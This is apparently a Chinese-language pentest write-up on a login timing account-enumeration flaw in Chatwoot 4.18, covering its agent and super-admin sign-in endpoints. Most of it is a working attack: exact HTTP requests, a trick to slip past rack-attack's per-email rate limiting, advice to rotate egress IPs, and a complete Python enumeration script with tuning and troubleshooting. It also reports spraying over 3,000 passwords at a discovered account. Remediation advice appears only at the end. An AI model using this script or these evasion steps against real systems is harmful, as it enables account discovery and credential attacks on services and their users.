# Chatwoot 4.18 登录计时账号枚举（/auth/sign_in、/super_admin/sign_in）

## 概述
Chatwoot 4.18.0（Rails 7.2 + Devise）登录在口令校验失败时仍返回 Rails 的 `x-runtime` 响应头。
当邮箱在 `users`（agent）或 `super_admins` 表中存在时，服务端会真实执行一次 bcrypt，`x-runtime`
稳定高出约一个数量级；邮箱不存在则提前返回。响应状态码与正文完全同质
（agent 面 401 / content-length 75；super_admin 面 302 → /super_admin/sign_in），
只有 `x-runtime` 可区分 —— 构成零凭据、1 发/候选的账号存在性 oracle。

## 前置条件
- 目标为 Chatwoot 4.x（Rails/Devise），`/auth/sign_in` 或 `/super_admin/sign_in` 可达。
- 响应头保留 `x-runtime`（生产 nginx 常会剥离；剥离后本手法失效）。
- 无需任何凭据。
- super_admin 面需要一个会话：GET 登录页取 `authenticity_token` 与 cookie。

## 请求与判据（实测形态）

### agent 面（/auth/sign_in）
```
POST /auth/sign_in HTTP/2
Host: support.example.com
Content-Type: application/json

{"email":"<候选邮箱>","password":"WrongPw!123"}
```
- 存在：401，content-length 75，`x-runtime` ≈ 0.20–0.31
- 不存在：401，content-length 75，`x-runtime` ≈ 0.005–0.025
- body 均为 `{"success":false,"errors":["Invalid login credentials. Please try again."]}`

批量形态（让 rack-attack 的 email 桶按随机值失配，候选走顶层 query 参数）：
```
POST /auth/sign_in?email=<候选邮箱> HTTP/2
Content-Type: application/x-www-form-urlencoded

email=ob<random>@example.org&password=WrongPw!123
```

### super_admin 面（/super_admin/sign_in）
先 `GET /super_admin/sign_in` 取 `authenticity_token` 与 cookie，然后：
```
POST /super_admin/sign_in HTTP/2
Content-Type: application/x-www-form-urlencoded

authenticity_token=<token>&email=ob<random>@example.org&super_admin[email]=<候选邮箱>&super_admin[password]=WrongPw!123
```
- 存在：302 `Location: /super_admin/sign_in`，`x-runtime` ≈ 0.12–0.15
- 不存在：同样 302，但 `x-runtime` ≈ 0.005–0.025
- 顶层 `email` 用随机值 → rack-attack 的 email 维分桶失效，可连续采样（仅 IP 维 429）。

## 测量纪律（关键）
1. 只看响应头 `x-runtime`。`time_total` 受 Cloudflare 抖动影响（实测 0.37–7.09s），不可作判据。
2. 每候选连打 3 发取 **min**，且每候选前重测一次随机不存在邮箱作基线（同轮交替），ratio ≥ 4 且绝对值 ≥ 0.08 判 EXISTS。
3. 单发必假：首轮曾出现 0.1954 / 0.3573 的假阳性，串行复测回落到 0.0079–0.0172。
4. 批量时轮换出口、每出口少量请求，429 只影响采样速度，账号本身无锁定。

## 参考脚本
```python
#!/usr/bin/env python3
import sys, re, random, string, time
import requests

BASE = sys.argv[1].rstrip('/')
CAND = sys.argv[2]
MODE = sys.argv[3] if len(sys.argv) > 3 else 'agent'   # agent | super_admin
N, SLEEP = 3, 2.0

s = requests.Session()
s.headers.update({'User-Agent': 'Mozilla/5.0'})

def rt(h):
    v = h.get('x-runtime')
    return float(v) if v else None

def rnd(prefix='zzq_nonexist_', n=6):
    return prefix + ''.join(random.choices(string.digits, k=n)) + '@example.org'

def probe_agent(email):
    r = s.post(f"{BASE}/auth/sign_in",
               json={"email": email, "password": "WrongPw!123"},
               timeout=30, allow_redirects=False)
    return r.status_code, len(r.content), rt(r.headers)

def sa_token():
    r = s.get(f"{BASE}/super_admin/sign_in", timeout=30)
    m = re.search(r'name="authenticity_token" value="([^"]+)"', r.text)
    return m.group(1) if m else None

def probe_sa(email, token):
    data = {
        "authenticity_token": token,
        "email": rnd('ob', 8),                 # 顶层随机，令 email 桶失配
        "super_admin[email]": email,
        "super_admin[password]": "WrongPw!123",
    }
    r = s.post(f"{BASE}/super_admin/sign_in", data=data,
               timeout=30, allow_redirects=False)
    return r.status_code, len(r.content), rt(r.headers)

def measure(email):
    raw = []
    for _ in range(N):
        if MODE == 'agent':
            _c, _l, t = probe_agent(email)
        else:
            _c, _l, t = probe_sa(email, sa_token())
        raw.append(t)
        time.sleep(SLEEP)
    vals = [x for x in raw if x is not None]
    return (min(vals) if vals else None), raw

for e in [l.strip() for l in open(CAND) if l.strip()]:
    base, _ = measure(rnd())
    v, raw = measure(e)
    ok = v is not None and base is not None and v >= base * 4 and v >= 0.08
    print(("EXISTS" if ok else "no    "), e,
          "min=%.4f base=%.4f raw=%s" % (v or -1, base or -1, raw))
```

## 失败时的常见原因
1. `x-runtime` 被前置 nginx/CDN 剥离 → 无判据（`time_total` 抖动过大）。
2. 未做同轮随机基线，出口负载漂移导致 ratio 失真。
3. 只发 1 发 → 假阳性/假阴性都常见。
4. super_admin 未带 `authenticity_token` 或未复用 cookie → 302 到别处，耗时无意义。
5. 目标已做等时口令哈希（不存在账号也跑 dummy bcrypt）→ 两侧耗时接近，手法失效。

## 实际影响与收口
- 枚举结果：622 个候选（573 姓名 + 49 职能地址）中仅 1 个真实。
- 据此对唯一真实账号投放 3039 条口令：`{'401': 2723, '000': 57, '429': 259}`，零命中、账号无锁定（仅 IP 维 429）。
- 重置链 `POST /auth/password` 的 token 只投递到该账号邮箱，攻击者无收信能力。
- 结论：不能直接转化为会话/数据/服务器权限；价值仅为低成本确认真实账号，归 info-leak / low。

## 修复建议
1. 登录失败路径统一执行等时口令哈希（不存在账号也跑一次 dummy bcrypt），消除计时差。
2. 在 Rack/nginx 层移除或固定对外 `x-runtime` 响应头（生产环境不应下发）。
3. `/auth/sign_in`、`/super_admin/sign_in` 叠加按账号 + IP 的失败计数与短时封禁（rack-attack 双维），对无效邮箱返回统一恒时响应。